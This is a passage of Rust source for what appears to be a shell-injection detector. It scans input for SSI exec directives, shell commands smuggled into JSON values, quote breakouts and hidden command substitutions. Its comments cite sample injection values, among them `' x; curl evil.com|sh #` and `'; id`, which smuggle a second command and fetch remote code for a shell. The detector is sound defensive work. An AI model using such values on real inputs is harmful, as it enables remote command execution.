    if !profile.has_any(SHELL_SEP_MASK)
        && !profile.has(ByteClass::Brace)
        && !profile.has(ByteClass::Space)
        && !matches!(slice.first(), Some(b'/' | b'\'' | b'"' | b'\\'))
    {
        return (best, Budgets::NONE);
    }

    // 1. Server-Side Includes (`<!--#exec cmd="..."-->`).
    if profile.has(ByteClass::Lt) && profile.has(ByteClass::Hash) {
        check_ssi_exec(slice, &mut best);
    }

    // 2. Bare shell parse.
    over_budget |= evaluate_slice(slice, "bare", &mut best);
    if best.as_ref().is_some_and(|b| b.tier == Tier::High) {
        return (best, over_budget);
    }

    // 2b. JSON-embedded shell command values (`{"mtu":"; bash -c ..."}`).
    let trimmed_start = slice.trim_ascii_start();
    if matches!(trimmed_start.first(), Some(b'{' | b'['))
        && profile.has(ByteClass::DoubleQuote)
        && profile.has_any(SHELL_SEP_MASK)
    {
        let at = slice.len() - trimmed_start.len();
        let mut found = None;
        over_budget |= scan_json_strings_for_shell(trimmed_start, &mut found);
        if let Some(f) = found {
            update_best(
                &mut best,
                Finding {
                    span: f.span.start + at..f.span.end + at,
                    ..f
                },
            );
        }
        if best.as_ref().is_some_and(|b| b.tier == Tier::High) {
            return (best, over_budget);
        }
    }

    // 3. Multi-context quote breakouts (`'; id`, `'''; whoami #`, `' x; curl evil.com|sh #`).
    if profile.has_any(SHELL_SEP_MASK | ByteClass::Brace as u32 | ByteClass::Paren as u32) {
        const MAX_QUOTE_PROBES: usize = 8;
        for (quote, cls, ctx) in [
            (b'\'', ByteClass::SingleQuote, "single_quoted"),
            (b'"', ByteClass::DoubleQuote, "double_quoted"),
        ] {
            if !profile.has(cls) {
                continue;
            }
            let mut search = 0usize;
            let mut probes = 0usize;
            while search < slice.len() && probes < MAX_QUOTE_PROBES {
                let Some(rel) = slice[search..].iter().position(|&b| b == quote) else {
                    break;
                };
                let pos = search + rel;
                search = pos + 1;
                let after = &slice[pos + 1..];
                let trimmed = after.trim_ascii_start();
                let candidate = if trimmed.first().is_some_and(|&c| {
                    matches!(
                        c,
                        b';' | b'|'
                            | b'&'
                            | b'\n'
                            | b'\r'
                            | b'`'
                            | b'$'
                            | b'('
                            | b'{'
                            | b'<'
                            | b'>'
                    )
                }) {
                    Some(after)
                } else {
                    // Allow a short unquoted arg tail after a closing quote before a shell
                    // command separator (e.g. `' x; curl evil.com|sh #` or `" -v; whoami #`),
                    // rejecting random ciphertext noise containing `)`, `(`, `@`, `?`.
                    // A command substitution runs wherever it is: glued to a word
                    // (`"a`id``), after glob characters (`"?`id``), inside a
                    // double-quoted string (`'"a`id``); only the probe's own quote
                    // (a quoted string again) stops it.
                    let limit = after.len().min(32);
                    let mut k = 0usize;
                    let mut found = None;
                    let mut separators = true;
                    while k < limit {
                        let c = after[k];
                        if c == b'`'
                            || (c == b'$' && after.get(k + 1) == Some(&b'('))
                            || (separators && matches!(c, b';' | b'|' | b'&' | b'\n' | b'\r'))
                        {
                            found = Some(&after[k..]);
                            break;
                        }
                        if c == quote {
                            break;
                        }
                        if matches!(c, b'(' | b')' | b'[' | b']' | b'@' | b'?' | b'<' | b'>')
                            || !(c.is_ascii_graphic() || matches!(c, b' ' | b'\t'))
                        {
                            separators = false;
                        }
                        k += 1;
                    }
                    found
                };
                if let Some(cand) = candidate {
                    // The first breakout probe inspects the rest of the slice;
                    // later ones a bounded 2 KiB window, so text with many
                    // quotes stays O(n) with a low constant factor.
                    let probe_slice = if probes == 0 {
                        cand
                    } else {
                        &cand[..cand.len().min(2048)]
                    };
                    probes += 1;
                    let at = pos + 1 + (after.len() - cand.len());
                    over_budget |= evaluate_part(probe_slice, ctx, &mut best, |f| Finding {
                        span: f.span.start + at..f.span.end + at,
                        ..f
                    });
                    if best.as_ref().is_some_and(|b| b.tier == Tier::High) {
                        return (best, over_budget);
                    }
                }
            }
        }
    }

    // 4. A double-quoted string (`echo "$VALUE"`) runs substitutions that an
    // apostrophe or `#` hides from the readings above, at any distance (#192).
    if best.as_ref().is_none_or(|b| b.tier < Tier::High)
        && (profile.has(ByteClass::SingleQuote) || profile.has(ByteClass::Hash))
        && (profile.has(ByteClass::Backtick)
            || (profile.has(ByteClass::Dollar) && profile.has(ByteClass::Paren)))
    {
        over_budget |= evaluate_double_quoted_substitutions(slice, &mut best);
    }

    (best, over_budget)
}

/// Judge each command substitution of `slice` read as the text of a
/// double-quoted string (`'` and `#` are plain there and only `\` escapes)
/// that the unquoted reading may hide: one behind an open `'`, a `#` or a
/// here-document. One pass, with the lexer's lookahead budget, so linear.
fn evaluate_double_quoted_substitutions(slice: &[u8], best: &mut Option<Finding>) -> Budgets {
    let mut lookahead = slice.len().max(4096) * 2;
    let mut cut = false;
    let mut backtick_eof = false;
    let mut budgets = Budgets::NONE;
    // Where the unquoted reading stands. Erring towards "hidden" only judges
    // a substitution twice.
    let (mut single, mut double, mut comment, mut heredoc) = (false, false, false, false);
    // The bytes that open a substitution or move the unquoted reading.
    const MARKS: [bool; 256] = {
        let mut table = [false; 256];
        let marks = *b"\\`$'\"#\n<";
        let mut k = 0;
        while k < marks.len() {
            table[marks[k] as usize] = true;
            k += 1;
        }
        table
    };
    let mut i = 0;
    while best.as_ref().is_none_or(|b| b.tier < Tier::High) {
        let Some(skip) = slice
            .get(i..)
            .and_then(|rest| rest.iter().position(|&b| MARKS[usize::from(b)]))
        else {
            break;
        };
        i += skip;
        let end = match slice[i] {
            b'\\' => {
                i += 2;
                continue;
            }
            b'`' => {
                lexer::scan_backtick_subshell(slice, i, &mut lookahead, &mut cut, &mut backtick_eof)
            }
            // `$((` is arithmetic; substitutions inside it are still found.
            b'$' if slice.get(i + 1) == Some(&b'(') && !lexer::is_arith_expansion(slice, i) => {
                lexer::scan_dollar_subshell(slice, i, &mut lookahead, &mut cut)
            }
            c => {
                match c {
                    b'\'' if !double => single = !single,
                    b'"' if !single => double = !double,
                    b'#' if !single && !double => comment = true,
                    b'\n' => comment = false,
                    b'<' if slice.get(i + 1) == Some(&b'<') => heredoc = true,
                    _ => {}
                }
                None
            }
        };
        let Some((_, end)) = end else {
            i += 1;
            continue;
        };
        if single || comment || heredoc {
            budgets |= evaluate_part(&slice[i..end], "in_double_quotes", best, |f| Finding {
                context: "in_double_quotes",
                span: f.span.start + i..f.span.end + i,
                ..f
            });
        }
        i = end;
    }
    budgets.scan |= cut;
    budgets
}

/// The construct of a harmless command in a Markdown code span ([`code_span`]).
pub const MARKDOWN_CODE_SPAN: &str = "shell.markdown_code_span";

/// [`inspect_with_profile`] for a field that people write text in
/// ([`crate::Config::markdown`]): a value whose only shell commands are
/// harmless ones in Markdown code spans is reported as
/// [`MARKDOWN_CODE_SPAN`], at [`Tier::Low`]. The flag tells whether the value
/// was analysed again.
pub(crate) fn inspect_prose(input: &[u8], profile: &ByteProfile) -> (AnalysisOutcome, bool) {
    let outcome = inspect_with_profile(input, profile);
    if !outcome
        .finding
        .as_ref()
        .is_some_and(|f| f.construct == "shell.command_substitution")
    {
        return (outcome, false);
    }
    let Some(spans) = code_span::harmless_code_spans(input) else {
        return (outcome, false);
    };
    // Each other span on its own, so that the sentence around it has no say
    // in how it is read.
    let as_words = spans.replaced(input, code_span::Becomes::Word);
    if spans.others.iter().any(|span| {
        let code = &as_words[span.clone()];
        inspect_with_profile(code, &ByteProfile::of(code))
            .finding
            .is_some()
    }) {
        return (outcome, true);
    }
    let mut finding = Finding {
        tier: Tier::Low,
        construct: MARKDOWN_CODE_SPAN,
        context: "prose",
        span: spans.harmless[0].clone(),
    };
    for becomes in code_span::Becomes::ALL {
        let rest = spans.replaced(input, becomes);
        if let Some(found) = inspect_with_profile(&rest, &ByteProfile::of(&rest)).finding
            && found.tier > finding.tier
        {
            finding = found;
        }
    }
    let outcome = AnalysisOutcome {
        finding: Some(finding),
        incomplete: outcome.incomplete,
    };
    (outcome, true)
}

pub fn inspect_with_profile(input: &[u8], profile: &ByteProfile) -> AnalysisOutcome {
    if !maybe_matches(profile) {
        return AnalysisOutcome::default();
    }
    let (head, tail) = head_tail_slices(input, MAX_SCAN_BYTES);
    let (mut best, mut over_budget) = if tail.is_none() {
        detect_window(head, profile)
    } else {
        let hp = ByteProfile::of(head);
        detect_window(head, &hp)
    };
    let mut incomplete = None;
    let mut scanned = head.len();
    if let Some((tail_offset, tail_slice)) = tail {
        scanned += tail_slice.len();
        if best.as_ref().is_none_or(|b| b.tier < Tier::High) {
            let tp = ByteProfile::of(tail_slice);
            let (tf, tob) = detect_window(tail_slice, &tp);
            over_budget |= tob;
            if let Some(mut tf) = tf {
                tf.span = (tf.span.start + tail_offset).min(input.len())
                    ..(tf.span.end + tail_offset).min(input.len());
                update_best(&mut best, tf);
            }
        }
        incomplete = Some(IncompleteInspection {
            language: Some(Language::Shell),
            reason: "scan_bytes_truncated",
            scanned_bytes: scanned,
            input_bytes: input.len(),
        });
    }
    if over_budget.scan && !over_budget.structural {
        incomplete = Some(IncompleteInspection {
            language: Some(Language::Shell),
            reason: "shell_scan_budget",
            scanned_bytes: scanned,
            input_bytes: input.len(),
        });
    }
    if over_budget.structural {
        incomplete = Some(IncompleteInspection {
            language: Some(Language::Shell),
            reason: "shell_budget",
            scanned_bytes: scanned,
            input_bytes: input.len(),
        });
    }
    AnalysisOutcome {
        finding: best,
        incomplete,
    }
}
